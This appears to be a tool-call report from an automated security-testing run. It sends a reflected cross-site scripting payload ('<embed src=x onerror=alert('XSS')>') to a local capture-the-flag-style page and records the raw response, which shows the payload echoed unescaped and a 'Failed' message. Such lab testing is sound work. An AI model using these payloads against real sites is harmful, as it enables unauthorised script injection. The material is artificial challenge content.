# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-7
- **Identifier**: embed_onerror_phantomjs
- **Call ID**: 3Kl9ZOCNpDclgYmtKNSsC3uwjth

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
query-params: name=<embed src=x onerror=alert('XSS')>
redirect-times: 3
show-request: "yes"
timeout: 15
url: http://127.0.0.1:32831/page
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32831/page)
[info] request packet (230 bytes):
GET /page?name=%3Cembed+src%3Dx+onerror%3Dalert%28%27XSS%27%29%3E HTTP/1.1
Host: 127.0.0.1:32831
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32831 is open
[info] dns: 194ns, connect: 238.243µs, server: 194.415822ms, total: 195.464038ms
[info] response: HTTP/1.0 200 OK (body size: 950)
[info] request packet [size:230] saved to /home/djx/yakit-projects/temp/http-request-656333890.txt
[info] response packet [size:1105] saved to /home/djx/yakit-projects/temp/http-response-2101307039.txt
[info] response packet (1105 bytes):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 10 Dec 2026 03:29:02 GMT
Content-Length: 950


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss14.css">
            <title>Dalgona - Triangle</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name...">
                    <embed src=x onerror=alert('XSS')>
                </form>
            </div>
        </div>
    </html>

``````````

## STDERR

(empty)
